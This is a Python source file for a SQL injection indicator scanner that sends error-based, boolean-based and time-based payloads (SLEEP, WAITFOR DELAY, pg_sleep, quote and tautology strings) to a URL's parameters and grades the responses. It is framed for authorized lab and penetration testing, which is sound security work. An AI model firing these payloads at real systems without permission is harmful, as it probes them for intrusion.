#!/usr/bin/env python3
"""SQL injection tester: error, boolean and time-based indicators.

For every query parameter (from --url or --param) this sends a bounded
payload ladder and grades responses:

- error-based    database error text leaked (MySQL/Postgres/MSSQL/SQLite/Oracle)
- boolean-based  `' AND '1'='1` reproduces the baseline while `' AND '1'='2`
                 differs — the parameter is being interpolated into a query
- time-based     SLEEP/WAITFOR/pg_sleep payloads delay the response

These are INDICATORS, not confirmed exploits — each row names the evidence so
you can verify manually in your lab.

AUTHORIZED USE: lab apps you run, or targets in your written scope.

Examples:
    gravyard webtest sqli --url "http://localhost:8080/item?id=1"
    gravyard webtest sqli --url "http://localhost:8080/item?id=1" --param id
    gravyard webtest sqli --url "http://localhost:8080/item?id=1" --no-time
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

if not __package__:
    sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from core.cli import common_flags, standalone
from core.output import fail, render_record, render_rows, success, warn
from webtest import http_client

DB_ERRORS = (
    ("mysql", "you have an error in your sql syntax"),
    ("mysql", "warning: mysql"),
    ("postgres", "syntax error at or near"),
    ("postgres", "pg_query"),
    ("mssql", "unclosed quotation mark"),
    ("mssql", "incorrect syntax near"),
    ("sqlite", "unrecognized token"),
    ("sqlite", "sqlite3."),
    ("oracle", "ora-"),
)

ERROR_PAYLOADS = (
    ("quote-single", "'"),
    ("quote-double", '"'),
    ("paren-quote", "')"),
    ("or-tautology", "' OR '1'='1"),
)
TIME_PAYLOADS = (
    ("mysql-sleep", "1' AND SLEEP({delay})-- "),
    ("mssql-waitfor", "1'; WAITFOR DELAY '0:0:{delay}'-- "),
    ("postgres-sleep", "1'||pg_sleep({delay})||'"),
)


def detect_db_error(body: str) -> str:
    """Database engine name when error text is present — pure, testable."""
    low = body.lower()
    for engine, needle in DB_ERRORS:
        if needle in low:
            return engine
    return ""


def add_arguments(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("--url", required=True,
                        help='endpoint WITH its query string (e.g. "...?id=1")')
    parser.add_argument("--param", help="test one parameter only")
    parser.add_argument("--delay", type=float, default=5.0, help="time-based sleep seconds")
    parser.add_argument("--no-time", action="store_true", help="skip the time-based ladder")
    parser.add_argument("--insecure", action="store_true", help="skip certificate verification")
    parser.add_argument("--timeout", type=float, default=12.0)


def _split_url(url: str) -> tuple[str, list[tuple[str, str]]]:
    split = urlsplit(url)
    base = urlunsplit((split.scheme, split.netloc, split.path, "", ""))
    params = parse_qsl(split.query, keep_blank_values=True)
    if not params:
        fail('--url must carry a query string, e.g. "...?id=1"')
    return base, params


def _rebuild(base: str, params: list[tuple[str, str]]) -> str:
    return base + "?" + urlencode(params)


def run(args: argparse.Namespace) -> int:
    base, params = _split_url(args.url)
    if args.param:
        params = [p for p in params if p[0] == args.param]
        if not params:
            fail(f"--param {args.param!r} not present in --url query")
    rows: list[dict] = []
    tested = 0

    for key, original in params:
        # baseline: the untouched URL
        try:
            baseline = http_client.request(_rebuild(base, params), timeout=args.timeout,
                                           insecure=args.insecure)
        except ConnectionError as exc:
            fail(str(exc))

        for payload_name, payload in ERROR_PAYLOADS:
            tested += 1
            try:
                response = http_client.request(
                    _rebuild(base, [(k, payload if k == key else v) for k, v in params]),
                    timeout=args.timeout, insecure=args.insecure)
            except ConnectionError as exc:
                fail(str(exc))
            engine = detect_db_error(response.text)
            if engine:
                rows.append({"param": key, "kind": "error-based", "payload": payload_name,
                             "evidence": f"{engine} error text in response"})

        if not args.no_time:
            for payload_name, template in TIME_PAYLOADS:
                payload = template.format(delay=int(args.delay))
                tested += 1
                try:
                    started = time.monotonic()
                    http_client.request(
                        _rebuild(base, [(k, payload if k == key else v) for k, v in params]),
                        timeout=args.timeout + args.delay, insecure=args.insecure)
                    elapsed = time.monotonic() - started
                except ConnectionError as exc:
                    fail(str(exc))
                if elapsed >= args.delay * 0.8:
                    rows.append({"param": key, "kind": "time-based", "payload": payload_name,
                                 "evidence": f"response delayed {elapsed:.1f}s (baseline "
                                             f"{baseline.elapsed:.1f}s)"})

        # boolean-based: tautology vs contradiction vs baseline
        tautology = f"{original}' AND '1'='1"
        contradiction = f"{original}' AND '1'='2"
        responses = {}
        for label, value in (("true", tautology), ("false", contradiction)):
            tested += 1
            try:
                responses[label] = http_client.request(
                    _rebuild(base, [(k, value if k == key else v) for k, v in params]),
                    timeout=args.timeout, insecure=args.insecure)
            except ConnectionError as exc:
                fail(str(exc))
        true_r, false_r = responses["true"], responses["false"]
        same_as_baseline = (true_r.status == baseline.status
                            and abs(len(true_r.body) - len(baseline.body)) <= 16)
        differs = (false_r.status != true_r.status
                   or abs(len(false_r.body) - len(true_r.body)) > 16)
        if same_as_baseline and differs:
            rows.append({"param": key, "kind": "boolean-based", "payload": "' AND '1'='1 vs '2",
                         "evidence": "true-branch matches baseline, false-branch differs"})

    summary = {"url": args.url, "params": len(params), "requests": tested,
               "indicators": len(rows)}
    if args.json:
        print(json.dumps({**summary, "findings": rows}, indent=2))
    else:
        print(render_record(summary))
        if rows:
            print()
            print(render_rows(rows, columns=["kind", "param", "payload", "evidence"]))
    if rows:
        warn(f"{len(rows)} SQLi indicator(s) — verify manually before reporting; "
             "these are indicators, not confirmed exploits")
        return 1
    success("no SQL injection indicators across the payload ladder")
    return 0


def register(subparsers) -> None:
    parser = subparsers.add_parser(
        "sqli",
        parents=[common_flags()],
        help="SQL injection indicators: error, boolean and time-based",
        description="SQL injection indicator tester — error text, boolean differentials, "
        "time-based delays. Bounded request count.",
        epilog="AUTHORIZED USE: lab apps you run, or written-permission targets. See SCOPE.md.",
    )
    add_arguments(parser)
    parser.set_defaults(func=run)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="sqli",
        description="SQL injection indicator tester — error text, boolean differentials, "
        "time-based delays.",
        epilog="AUTHORIZED USE: lab apps you run, or written-permission targets.",
        parents=[common_flags()],
    )
    add_arguments(parser)
    parser.set_defaults(func=run)
    return standalone(parser, argv)


if __name__ == "__main__":
    raise SystemExit(main())
